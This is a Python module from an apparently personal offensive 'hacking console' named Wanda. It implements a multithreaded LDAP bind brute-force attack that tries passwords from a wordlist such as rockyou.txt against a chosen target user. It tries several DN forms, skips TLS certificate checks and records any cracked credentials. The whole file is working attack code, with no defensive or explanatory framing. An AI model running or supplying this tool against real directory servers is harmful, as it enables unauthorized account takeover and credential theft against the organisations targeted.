# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_ldap_brute.py — NEW FILE. LDAP auth brute.
import threading
import queue as _q
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "cred_ldap_brute",
    "category": "creds",
    "description": "LDAP brute — bind auth (needs ldap3)",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "RHOST": None,
    "RPORT": "389",
    "BASE_DN": "",     # e.g. dc=example,dc=com
    "USER": "admin",
    "USER_ATTR": "uid",  # uid | cn | sAMAccountName | mail
    "WORDLIST": "/data/data/com.termux/files/home/rockyou.txt",
    "DELAY": "0.3",
    "MAX_ATTEMPTS": "500",
    "THREADS": "2",
    "USE_SSL": "no",
    "TIMEOUT": "10",
}
REQUIRED = ["RHOST", "BASE_DN", "WORDLIST"]

_lock = threading.Lock()
_state = {"found": False, "attempts": 0, "stop": False}


def _try_one(host, port, base_dn, user_attr, user, pw, use_ssl, timeout, findings):
    if _state["stop"]:
        return False
    try:
        import ldap3
        from ldap3 import Server, Connection, Tls
        import ssl as _ssl
        if use_ssl:
            tls = Tls(validate=_ssl.CERT_NONE)
            server = Server(host, port=int(port), use_ssl=True, tls=tls, connect_timeout=timeout)
        else:
            server = Server(host, port=int(port), use_ssl=False, connect_timeout=timeout)
        # try user@domain form and uid=user,base_dn
        dn_candidates = [
            f"{user_attr}={user},{base_dn}",
            f"cn={user},{base_dn}",
            f"uid={user},{base_dn}",
            f"{user}@{base_dn.replace(',dc=', '.').replace('dc=', '')}",
        ]
        for dn in dn_candidates:
            try:
                conn = Connection(server, dn, pw, receive_timeout=timeout, auto_bind=True)
                if conn.bound:
                    with _lock:
                        found(f"Username - {user} and Password - {pw} found.")
                        _state["found"] = True
                        if findings:
                            findings.add_cred(user, pw, host, service="ldap")
                        _state["stop"] = True
                    conn.unbind()
                    return True
            except Exception:
                continue
    except ImportError:
        return None
    except Exception:
        return False
    return False


def _worker(host, port, base_dn, user_attr, user, q, delay, use_ssl, timeout, max_attempts, findings):
    while not _state["stop"]:
        try:
            pw = q.get(timeout=2)
        except Exception:
            return
        if pw is None:
            return
        with _lock:
            if _state["attempts"] >= max_attempts:
                _state["stop"] = True
                return
            _state["attempts"] += 1
        _try_one(host, port, base_dn, user_attr, user, pw, use_ssl, timeout, findings)
        time.sleep(delay)
        q.task_done()


def run(options, findings=None):
    try:
        import ldap3
    except ImportError:
        err("ldap3 not installed — install: pip install ldap3")
        return

    host = options["RHOST"].strip()
    port = options.get("RPORT", "389")
    base_dn = options["BASE_DN"].strip()
    user = options["USER"]
    user_attr = options.get("USER_ATTR", "uid")
    wl = options["WORDLIST"]
    delay = float(options.get("DELAY", "0.3"))
    max_attempts = int(options.get("MAX_ATTEMPTS", "500"))
    threads = max(1, min(4, int(options.get("THREADS", "2"))))
    use_ssl = options.get("USE_SSL", "no").lower() == "yes"
    timeout = int(options.get("TIMEOUT", "10"))

    module("LDAP BRUTE FORCE")
    info(f"Target: {host}:{port}  |  base DN: {base_dn}")
    info(f"User: {user}  |  user attr: {user_attr}")

    try:
        with open(wl, "r", encoding="latin-1") as f:
            pwds = [l.strip() for l in f if l.strip()][:max_attempts]
    except Exception as e:
        err(f"wordlist error: {e}")
        return
    info(f"loaded {len(pwds)} passwords")

    _state.update({"found": False, "attempts": 0, "stop": False})
    q = _q.Queue()
    for p in pwds:
        q.put(p)
    workers = []
    for _ in range(threads):
        t = threading.Thread(
            target=_worker,
            args=(host, port, base_dn, user_attr, user, q, delay, use_ssl, timeout, max_attempts, findings),
            daemon=True,
        )
        t.start()
        workers.append(t)

    start = time.time()
    for t in workers:
        t.join()
    elapsed = time.time() - start

    divider()
    if _state["found"]:
        success(f"LDAP brute — cracked ({_state['attempts']} attempts, {elapsed:.1f}s)")
    else:
        info(f"LDAP brute — {_state['attempts']} attempts, no match ({elapsed:.1f}s)")
